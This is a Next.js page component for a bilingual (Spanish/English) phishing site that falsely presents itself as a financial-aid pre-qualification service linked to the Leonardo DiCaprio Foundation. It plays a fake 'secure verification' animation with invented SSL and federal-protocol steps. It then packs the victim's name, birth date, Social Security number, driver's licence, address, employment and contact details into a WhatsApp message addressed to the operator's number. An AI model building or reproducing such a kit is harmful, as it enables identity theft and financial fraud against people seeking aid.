'use client';
import { useState, useEffect, Suspense } from 'react';
import { useSearchParams } from 'next/navigation';
import Link from 'next/link';

function ProcessingContent() {
  const searchParams = useSearchParams();
  const [lang, setLang] = useState<'en' | 'es'>('es');
  
  // Estados para la sincronización perfecta
  const [step, setStep] = useState(0);
  const [progress, setProgress] = useState(0);
  const [isCompleted, setIsCompleted] = useState(false);
  const [whatsappUrl, setWhatsappUrl] = useState('');

  // CONFIGURA TU NÚMERO DE WHATSAPP AQUÍ (Con código de país, sin espacios ni el signo +)
  const PHONE_NUMBER = "1234567890"; 

  const content = {
    en: {
      brand: "Hope & Future",
      title: "Secure Verification Server",
      subtitle: "Analyzing cross-reference metrics and protocol matching. Please do not close this window.",
      steps: [
        "INFORMATION RECEIVED",
        "DATA VERIFIED UNDER SSL",
        "PRE-QUALIFICATION GENERATED",
        "SENT TO AUDIT DEPARTMENT"
      ],
      finalTitle: "Pre-Qualification Request Successfully Received",
      finalDesc: "To officially claim your allocation, please establish contact via WhatsApp to secure your immediate validation and final approval protocol.",
      btnWhatsapp: "Connect to WhatsApp Desk →"
    },
    es: {
      brand: "Esperanza y Futuro",
      title: "Servidor de Verificación Seguro",
      subtitle: "Analizando métricas cruzadas y coincidencia de protocolos federales. Por favor, no cierre esta ventana.",
      steps: [
        "INFORMACIÓN RECIBIDA",
        "DATOS VERIFICADOS",
        "PRE-CALIFICACIÓN GENERADA",
        "ENVIADO AL DEPARTAMENTO DE REVISIÓN"
      ],
      finalTitle: "Solicitud de Precalificación Recibida Correctamente",
      finalDesc: "Para proceder con el reclamo de su asignación financiera, por favor comuníquese con nosotros vía WhatsApp para efectuar una validación de seguridad y su aprobación inmediata.",
      btnWhatsapp: "Conectar con Mesa de WhatsApp →"
    }
  };

  // Inicializar idioma según el formulario previo
  useEffect(() => {
    const urlLang = searchParams.get('lang');
    if (urlLang === 'en' || urlLang === 'es') {
      setLang(urlLang);
    }
  }, [searchParams]);

  const t = content[lang];

  // EFECTO DE SINCRONIZACIÓN FLUIDA: Sube el medidor y activa los pasos juntos
  useEffect(() => {
    const totalSteps = t.steps.length;
    
    const interval = setInterval(() => {
      setProgress(prev => {
        const currentTarget = (step + 1) * 25; 
        if (prev < currentTarget && prev < 100) {
          const nextVal = parseFloat((prev + 0.5).toFixed(1));
          return nextVal > currentTarget ? currentTarget : nextVal;
        }
        return prev;
      });
    }, 15);

    const expectedProgressForNextStep = (step + 1) * 25;
    if (progress >= expectedProgressForNextStep && step < totalSteps) {
      const stepTimer = setTimeout(() => {
        if (step < totalSteps - 1) {
          setStep(prev => prev + 1);
        } else {
          setStep(totalSteps);
          setIsCompleted(true);
        }
      }, 600); 
      return () => clearTimeout(stepTimer);
    }

    return () => clearInterval(interval);
  }, [step, progress, t.steps.length]);

  // EFECTO FINAL: Estructura el mensaje al llegar al 100% SIN REDIRECCIÓN AUTOMÁTICA
  useEffect(() => {
    if (isCompleted) {
      // Extraemos limpiamente todos los campos que ingresó el usuario
      const fn = searchParams.get('firstName') || '';
      const mn = searchParams.get('middleName') || '';
      const ln = searchParams.get('lastName') || '';
      const bdate = searchParams.get('birthDate') || '';
      const ssn = searchParams.get('ssn') || '';
      const dl = searchParams.get('driverLicense') || '';
      const street = searchParams.get('street') || '';
      const city = searchParams.get('city') || '';
      const zip = searchParams.get('zipCode') || '';
      const isUnemployed = searchParams.get('unemployed') === 'yes';
      const company = searchParams.get('companyName') || 'N/A';
      const occupation = searchParams.get('occupation') || 'N/A';
      const title = searchParams.get('jobTitle') || 'N/A';
      const phone = searchParams.get('phone') || '';
      const email = searchParams.get('email') || '';

      const fullName = `${fn} ${mn} ${ln}`.replace(/\s+/g, ' ');

      // Estructuramos el mensaje de forma pulcra
      const textMessage = `🏛️ *NUEVO EXPEDIENTE DE PRE-CALIFICACIÓN* 🏛️\n` +
        `----------------------------------------\n\n` +
        `👤 *DATOS PERSONALES*:\n` +
        `• *Nombre Completo:* ${fullName}\n` +
        `• *Fecha de Nacimiento:* ${bdate}\n` +
        `• *SSN:* ${ssn}\n` +
        `• *Licencia/ID:* ${dl}\n\n` +
        `📍 *UBICACIÓN RESIDENCIAL*:\n` +
        `• *Dirección:* ${street}\n` +
        `• *Ciudad:* ${city}\n` +
        `• *Zip Code:* ${zip}\n\n` +
        `💼 *MATRIZ LABORAL*:\n` +
        `• *Estado:* ${isUnemployed ? '❌ Desempleado' : '✅ Empleado'}\n` +
        (!isUnemployed ? `• *Empresa:* ${company}\n• *Ocupación:* ${occupation}\n• *Cargo:* ${title}\n` : '') + `\n` +
        `📞 *CANALES DE CONTACTO*:\n` +
        `• *Teléfono:* ${phone}\n` +
        `• *Email:* ${email}\n\n` +
        `----------------------------------------\n` +
        `⚙️ _Verificación certificada mediante cifrado SSL de Esperanza y Futuro._`;

      const finalUrl = `https://api.whatsapp.com/send?phone=${PHONE_NUMBER}&text=${encodeURIComponent(textMessage)}`;
      setWhatsappUrl(finalUrl);
    }
  }, [isCompleted, searchParams]);

  const currentAngle = -135 + (progress / 100) * 270;

  return (
    <div className="min-h-screen bg-[#fbf9f4] text-[#111111] font-sans antialiased selection:bg-[#111111] selection:text-white flex flex-col justify-between">
      
      <header className="flex justify-between items-center px-6 md:px-12 py-5 border-b border-[#e0dbd3] bg-[#fbf9f4]">
        <style dangerouslySetInnerHTML={{__html: `
          @import url('https://fonts.googleapis.com/css2?family=Alex+Brush&display=swap');
          .letra-firma { font-family: 'Alex Brush', cursive !important; }
        `}} />
        <div className="flex flex-col">
          <span className="text-xl md:text-2xl font-serif font-bold tracking-tight text-[#111111]">{t.brand}</span>
          <span className="letra-firma text-2xl md:text-3xl text-gray-700 mt-1 pl-0.5 leading-none">Leonardo DiCaprio Foundation</span>
        </div>
      </header>

      <main className="flex-grow flex items-center justify-center px-6 py-12">
        <div className="w-full max-w-xl bg-white border border-[#e0dbd3] rounded p-8 md:p-12 shadow-sm flex flex-col items-center">
          
          <div className="text-center mb-8 w-full">
            <span className="text-[9px] font-black tracking-widest text-amber-600 uppercase bg-amber-50 px-3 py-1 rounded-full border border-amber-200 inline-block mb-3 animate-pulse">
              {isCompleted ? "SYSTEM STATUS: SECURE LOGGED" : "PROCESSING MATRIX // ENCRYPTING"}
            </span>
            <h1 className="text-2xl font-serif font-medium text-[#111111] mb-2">{t.title}</h1>
            <p className="text-xs text-gray-400 max-w-sm mx-auto">{t.subtitle}</p>
          </div>

          {/* LISTA DE PASOS CORRECTA Y SINCRONIZADA */}
          <div className="w-full max-w-md space-y-3.5 mb-10">
            {t.steps.map((text, idx) => {
              const isReady = step > idx;
              const isCurrent = step === idx;
              return (
                <div 
                  key={idx} 
                  className={`flex items-center gap-4 p-3.5 rounded border transition-all duration-500 ${
                    isReady 
                      ? 'bg-emerald-50/60 border-emerald-200 text-emerald-900' 
                      : isCurrent 
                        ? 'bg-[#fbf9f4] border-gray-400 text-[#111111] shadow-sm font-medium scale-[1.01]' 
                        : 'bg-gray-50/50 border-gray-100 text-gray-300'
                  }`}
                >
                  <div className={`w-5 h-5 rounded-full flex items-center justify-center border text-[10px] transition-all duration-500 ${
                    isReady 
                      ? 'bg-emerald-500 border-emerald-600 text-white font-bold' 
                      : isCurrent 
                        ? 'border-[#111111] bg-[#111111] text-white' 
                        : 'border-gray-200 bg-white text-transparent'
                  }`}>
                    {isReady ? "✓" : isCurrent ? "●" : ""}
                  </div>
                  <span className="text-xs tracking-wider font-mono uppercase">{text}</span>
                </div>
              );
            })}
          </div>

          {/* MEDIDOR INTEGRAL EN PORCENTAJES SIN CONTENIDO DE INTERNET */}
          <div className="flex flex-col items-center justify-center p-6 bg-[#0f141c] w-full max-w-sm rounded-xl shadow-inner border border-slate-800 relative overflow-hidden">
            <div className="w-48 h-48 relative flex items-center justify-center">
              <svg className="w-full h-full transform -rotate-90" viewBox="0 0 100 100">
                <circle cx="50" cy="50" r="40" stroke="#1e293b" strokeWidth="6" fill="transparent" strokeDasharray="188 250" strokeLinecap="round" className="transform rotate-[45deg] origin-center" />
                <circle cx="50" cy="50" r="40" stroke="#22d3ee" strokeWidth="6" fill="transparent" strokeDasharray={`${(progress / 100) * 188} 250`} strokeLinecap="round" className="transform rotate-[45deg] origin-center transition-all duration-75 ease-out" />
              </svg>

              <div className="absolute w-1 h-20 bottom-1/2 left-1/2 origin-bottom transition-all duration-75 ease-out" style={{ transform: `translateX(-50%) rotate(${currentAngle}deg)` }}>
                <div className="w-1 h-14 bg-white rounded-full shadow-lg opacity-90" />
              </div>

              <div className="absolute text-center mt-6">
                <span className="text-4xl font-light tracking-tight font-mono text-white block">
                  {Math.floor(progress)}%
                </span>
                <span className="text-[8px] uppercase tracking-widest text-cyan-400 font-bold block mt-0.5 opacity-80">
                  {isCompleted ? "COMPLETED" : "AUDITING"}
                </span>
              </div>
            </div>

            <div className="flex justify-between w-full text-[9px] font-mono text-slate-500 px-4 mt-2">
              <span>0%</span>
              <span>25%</span>
              <span>50%</span>
              <span>75%</span>
              <span className="text-cyan-400">100%</span>
            </div>
          </div>

          {/* SECCIÓN FINAL CON EL BOTÓN VOLUNTARIO */}
          {isCompleted && whatsappUrl && (
            <div className="w-full mt-8 pt-6 border-t border-dashed border-[#e0dbd3] text-center animate-fadeIn">
              <h3 className="text-md font-serif text-emerald-800 font-bold mb-1">
                {t.finalTitle}
              </h3>
              <p className="text-xs text-gray-500 max-w-sm mx-auto mb-5 leading-relaxed normal-case font-normal">
                {t.finalDesc}
              </p>
              <a 
                href={whatsappUrl}
                target="_blank"
                rel="noopener noreferrer"
                className="inline-block bg-[#25D366] text-white text-[11px] font-black uppercase tracking-wider px-8 py-4 rounded shadow-md hover:bg-[#20ba59] transition-all transform hover:scale-[1.02]"
              >
                {t.btnWhatsapp}
              </a>
            </div>
          )}

        </div>
      </main>

      <footer className="border-t border-[#e0dbd3] py-6 text-center text-[10px] text-gray-400 bg-[#fbf9f4]">
        <p>© 2026 {t.brand} Foundation. Secure Pre-Qualification Routing System.</p>
      </footer>

      <style jsx global>{`
        @keyframes fadeIn {
          from { opacity: 0; transform: translateY(8px); }
          to { opacity: 1; transform: translateY(0); }
        }
        .animate-fadeIn {
          animation: fadeIn 0.6s cubic-bezier(0.16, 1, 0.3, 1) forwards;
        }
      `}</style>
    </div>
  );
}

export default function ProcessingPage() {
  return (
    <Suspense fallback={<div className="min-h-screen bg-[#fbf9f4] flex items-center justify-center text-xs font-mono text-gray-400">LOADING ENCRYPTION LAYER...</div>}>
      <ProcessingContent />
    </Suspense>
  );
}